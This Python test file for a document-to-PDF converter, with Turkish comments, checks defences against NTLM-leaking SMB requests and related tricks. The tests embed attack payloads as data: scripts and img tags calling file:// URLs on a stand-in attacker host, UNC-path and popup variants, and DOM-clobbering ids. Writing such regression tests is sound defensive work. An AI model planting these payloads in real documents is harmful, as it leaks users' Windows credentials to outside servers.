"""Güvenlik adım 3: HTML / Markdown baskısında `file://SUNUCU/...` (GUVENLIK_PLANI.md).

Kanıt: belgedeki betik `file://192.0.2.1` + `location.pathname` adresini istedi; izin denetimi
yalnızca yola baktığı için bunu "belgenin kendisi" sayıp geçirdi, Windows da 192.0.2.1:445'e SMB
bağlantısı açmaya çalıştı (SYN_SENT, System). Gerçek saldırıda bu, saldırganın sunucusu olur:
NTLM özeti sızar, "dosyalar internete çıkmaz" vaadi bozulur.

192.0.2.1 RFC 5737 belgeleme adresidir; internette yönlendirilmez.
"""

from __future__ import annotations

import threading
import time
from pathlib import Path

import psutil
import pytest
from PIL import Image

from toolia import engines
from toolia.convert import browser as br
from toolia.settings import Settings

BROWSER = engines.detect_browser(Settings()).path
needs_browser = pytest.mark.skipif(not BROWSER, reason="Edge/Chrome yok")
IP = "192.0.2.1"


@pytest.mark.parametrize("url", [
    f"file://{IP}/C:/Users/x/belge.html",
    "file://saldirgan.example/C:/belge.html",
    "file://%31%39%32.0.2.1/C:/belge.html",
    f"file://{IP}:445/C:/belge.html",
    "file://user@host/C:/belge.html",
])
def test_remote_file_urls_have_no_local_path(url):
    assert br.file_url_path(url) is None
    assert br.is_remote_file_url(url)


@pytest.mark.parametrize("url", ["file:///C:/Users/x/a.png", "file://localhost/C:/Users/x/a.png",
                                 "file://LOCALHOST/C:/Users/x/a.png"])
def test_local_file_urls_still_resolve(url):
    path = br.file_url_path(url)
    assert path is not None and path.name == "a.png"
    assert not br.is_remote_file_url(url)


class _Req:
    def __init__(self, url: str) -> None:
        self.url = url


class _Route:
    def __init__(self, url: str) -> None:
        self.request = _Req(url)
        self.result = None

    def continue_(self):
        self.result = "devam"

    def abort(self):
        self.result = "engel"


class _Page:
    pass


class _Ctx:
    """Denetim bağlamın tamamına kurulur (açılır pencereler dahil, G-05)."""

    def new_page(self):
        self.page = _Page()
        return self.page

    def route(self, pattern, fn):
        self.fn = fn


class _Browser:
    def new_context(self, **kw):
        self.ctx = _Ctx()
        return self.ctx


def _decide(url: str, allowed: Path) -> tuple[str, list[str]]:
    b, blocked = _Browser(), []
    br.new_offline_page(b, lambda p: p == allowed.resolve(), blocked)
    r = _Route(url)
    b.ctx.fn(r)
    return r.result, blocked


def test_route_blocks_own_path_behind_a_server_name(tmp_path):
    doc = tmp_path / "belge.html"
    doc.write_text("x", encoding="utf-8")
    own = doc.resolve().as_uri()  # file:///C:/...
    assert _decide(own, doc) == ("devam", [])
    sneaky = own.replace("file:///", f"file://{IP}/")
    assert _decide(sneaky, doc) == ("engel", [sneaky])
    warn = br.blocked_warnings([sneaky])
    assert warn == [f"Başka bir bilgisayardaki dosya güvenlik için açılmadı: {sneaky}"]


class _SmbWatch:
    """Baskı sürerken 192.0.2.1'e açılan bağlantıları toplar."""

    def __init__(self) -> None:
        self.seen: set = set()
        self._stop = threading.Event()
        self._t = threading.Thread(target=self._run, daemon=True)

    def _run(self) -> None:
        while not self._stop.is_set():
            for c in psutil.net_connections(kind="inet"):
                if c.raddr and c.raddr.ip == IP:
                    self.seen.add((c.raddr.port, c.status, c.pid))
            time.sleep(0.2)

    def __enter__(self):
        self._t.start()
        return self

    def __exit__(self, *exc):
        time.sleep(2)  # SYN birkaç saniye görünür kalır
        self._stop.set()
        self._t.join()


@needs_browser
@pytest.mark.parametrize("confine", [False, True])
def test_html_script_cannot_open_smb_connection(tmp_path, confine):
    from toolia.convert.html import print_html

    src = tmp_path / "belge.html"
    src.write_text(f"""<!doctype html><meta charset="utf-8"><body><p>deneme</p><script>
      const i = new Image(); i.src = 'file://{IP}' + location.pathname;
      document.body.appendChild(i);</script></body>""", encoding="utf-8")
    with _SmbWatch() as watch:
        res = print_html(src, tmp_path / "belge.pdf", browser_path=BROWSER, confine=confine)
    assert watch.seen == set()
    # confine: sayfa sanal http kökeninde; Chromium file: isteğini route'a gelmeden durdurur.
    assert confine or any("Başka bir bilgisayardaki dosya" in w for w in res.warnings), res.warnings


@needs_browser
def test_markdown_raw_html_cannot_open_smb_connection(tmp_path):
    """Notta betik çalışmaz, ama ham HTML ile notun bilinen bir resminin yolu sunucu adının
    arkasına yazılabilir (resim izin listesinde olduğu için yalnızca yol denetimi geçirirdi)."""
    from toolia.convert.markdown.render import MarkdownPrinter

    img = tmp_path / "a.png"
    Image.new("RGB", (8, 8), "red").save(img)
    sneaky = img.resolve().as_uri().replace("file:///", f"file://{IP}/")
    note = tmp_path / "not.md"
    note.write_text(f'# Not\n\n![](a.png)\n\n<img src="{sneaky}">\n', encoding="utf-8")
    with _SmbWatch() as watch, MarkdownPrinter(BROWSER, confine=True) as printer:
        res = printer.convert(note, tmp_path / "not.pdf")
    assert watch.seen == set()
    # G-06 ham HTML temizleyicisi sunucu adlı `file://` src'yi ayrıştırma aşamasında keser
    # (baskı motoruna ulaşsa bile route bekçisi ikinci savunma olarak durdurur).
    assert any(
        "Başka bir bilgisayardaki dosya" in w or "Resim açılamadı" in w
        for w in res.warnings
    ), res.warnings


@needs_browser
@pytest.mark.parametrize("opener", [
    "window.open('file://{ip}/p/a.html')",
    "window.open('file:////{ip}/p/a.html')",
    "const a = document.createElement('a'); a.href = 'file://{ip}/p/a.html';"
    " a.target = '_blank'; document.body.appendChild(a); a.click()",
])
@pytest.mark.parametrize("confine", [False, True])
def test_popup_cannot_open_smb_connection(tmp_path, opener, confine):
    """G-05: denetim yalnız ilk sayfaya kuruluydu; `window.open` ya da `target=_blank` ile açılan
    sayfa denetimsiz istek atabiliyordu. Artık bağlamın tamamına kurulu."""
    from toolia.convert.html import print_html

    src = tmp_path / "belge.html"
    src.write_text("<!doctype html><meta charset=\"utf-8\"><body><p>deneme</p><script>"
                   + opener.format(ip=IP) + "</script></body>", encoding="utf-8")
    with _SmbWatch() as watch:
        print_html(src, tmp_path / "belge.pdf", browser_path=BROWSER, confine=confine)
    assert watch.seen == set()
    assert (tmp_path / "belge.pdf").is_file()


@needs_browser
@pytest.mark.parametrize("confine", [False, True])
def test_unc_in_file_url_path_cannot_open_smb_connection(tmp_path, confine):
    """G-04: `file:////sunucu/...` sunucu adını yola koyar; yerel sayılıp `resolve()` ediliyordu."""
    from toolia.convert.html import print_html

    src = tmp_path / "belge.html"
    src.write_text(f'<!doctype html><meta charset="utf-8"><body><p>deneme</p>'
                   f'<img src="file:////{IP}/p/a.png"><img src="file://localhost//{IP}/p/b.png">'
                   "</body>", encoding="utf-8")
    with _SmbWatch() as watch:
        res = print_html(src, tmp_path / "belge.pdf", browser_path=BROWSER, confine=confine)
    assert watch.seen == set()
    assert confine or any("Başka bir bilgisayardaki dosya" in w for w in res.warnings), res.warnings


@needs_browser
def test_d01_uploaded_html_cannot_read_host_path(tmp_path):
    """D-01: yüklenen HTML `file://` adresinden açılıyordu; betiği `location.href` ile
    bilgisayardaki tam yolu (kullanıcı adı dahil) okuyup PDF'e yazabiliyordu. Telefon modunda bu
    PDF cihaza gider. Artık sanal bir http kökeninden sunuluyor."""
    import pymupdf

    from toolia.convert.html import print_html

    folder = tmp_path / "GizliKlasorAdi"
    folder.mkdir()
    src = folder / "belge.html"
    src.write_text('<!doctype html><meta charset="utf-8"><body><p id="p">x</p><script>'
                   "document.getElementById('p').textContent = 'KONUM=' + location.href"
                   " + ' TABAN=' + document.baseURI;</script></body>", encoding="utf-8")
    res = print_html(src, tmp_path / "belge.pdf", browser_path=BROWSER, confine=True)
    with pymupdf.open(res.output) as doc:
        text = " ".join(page.get_text() for page in doc)
    assert "KONUM=" in text  # betik çalıştı
    assert "GizliKlasorAdi" not in text and "file:" not in text, text


@needs_browser
def test_d01_note_element_is_not_a_render_result():
    """D-01: nottaki ham `<a id="__sonuc">` öğesi `window.__sonuc`'u tanımlı gösteriyordu
    (DOM clobbering). Baskı "sonuç hazır" koşulunu bununla geçip formüller çizilmeden
    başlayabilir ya da sonucu okuyamayıp düşebilirdi (yarışı genelde betik kazanıyor; burada
    betik hiç yok)."""
    from playwright.sync_api import sync_playwright

    from toolia.convert.markdown import render

    with sync_playwright() as pw:
        browser = pw.chromium.launch(executable_path=BROWSER, headless=True)
        page = browser.new_page()
        page.set_content('<a id="__sonuc"></a><a id="__sonuc"></a>')
        fooled = page.evaluate(f"() => Boolean({render.RESULT_READY_JS})")
        page.evaluate("window.__sonuc = {errors: [], broken: []}")
        ready = page.evaluate(f"() => Boolean({render.RESULT_READY_JS})")
        browser.close()
    assert not fooled and ready


@needs_browser
def test_d01_note_with_clobbering_ids_still_renders(tmp_path):
    import pymupdf

    from toolia.convert.markdown.render import MarkdownPrinter

    note = tmp_path / "not.md"
    note.write_text('# Not\n\n<a id="__sonuc"></a><a id="__sonuc"></a>\n\n$$\\frac{a}{b}$$\n\n'
                    "$\\bad{x}$\n", encoding="utf-8")
    with MarkdownPrinter(BROWSER, confine=True) as printer:
        res = printer.convert(note, tmp_path / "not.pdf")
    assert any("formül çizilemedi" in w for w in res.warnings), res.warnings
    with pymupdf.open(tmp_path / "not.pdf") as doc:
        text = doc[0].get_text()
    assert "\\frac" not in text, text  # formül çizildi


@needs_browser
def test_preview_images_only_from_asset_path(tmp_path):
    """G-06: önizleme CSP'si `img-src 'self'` idi; notun `<img src="/api/...">`'i uygulamanın
    kökeninde oturumlu GET isteği atıyordu (ör. /api/update GitHub'a çıkar). Artık resimler yalnız
    /api/md/asset/ yolundan. Gerçek sunucu ve tarayıcı: önizleme, arayüzdeki gibi srcdoc
    çerçevesinde açılır ve tarayıcının attığı istekler izlenir."""
    import socket

    from playwright.sync_api import sync_playwright

    from toolia import desktop

    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        port = s.getsockname()[1]
    server = desktop._Server(Settings(data_dir=tmp_path / "veri", port=port), lock=False)
    assert server.start(timeout=60)
    img = tmp_path / "devre.png"
    Image.new("RGB", (8, 8), "red").save(img)
    try:
        with sync_playwright() as pw:
            browser = pw.chromium.launch(executable_path=BROWSER, headless=True)
            page = browser.new_page()
            seen: list[str] = []  # sunucuya ulaşıp yanıt alan istekler
            failed: list[tuple[str, str]] = []  # CSP'nin durdurdukları da olay üretir
            page.on("requestfinished", lambda r: seen.append(r.url))
            page.on("requestfailed", lambda r: failed.append((r.url, r.failure or "")))
            page.goto(server.url + "/")
            up = page.request.post(server.url + "/api/files", multipart={
                "files": {"name": "devre.png", "mimeType": "image/png",
                          "buffer": img.read_bytes()}}, headers={"Origin": server.url})
            fid = up.json()[0]["id"]
            text = "\n\n".join(["![[devre.png]]", '<img src="/api/files?kanit=1">', ""])
            html = page.request.post(server.url + "/api/md/preview", data={
                "text": text, "attachments": [fid]}, headers={"Origin": server.url}).json()["html"]
            seen.clear()
            failed.clear()
            page.evaluate("""html => new Promise(done => {
                const f = document.createElement('iframe');
                f.setAttribute('sandbox', 'allow-scripts allow-same-origin');
                f.onload = () => setTimeout(done, 1500);
                f.srcdoc = html;
                document.body.appendChild(f);
            })""", html)
            browser.close()
    finally:
        server.stop()
    assert any("/api/md/asset/" in u for u in seen), seen  # notun kendi resmi yüklenir
    assert not any("kanit=1" in u for u in seen), seen  # başka bir uca istek gitmez
    assert any("kanit=1" in u and "CSP" in why.upper() for u, why in failed), failed
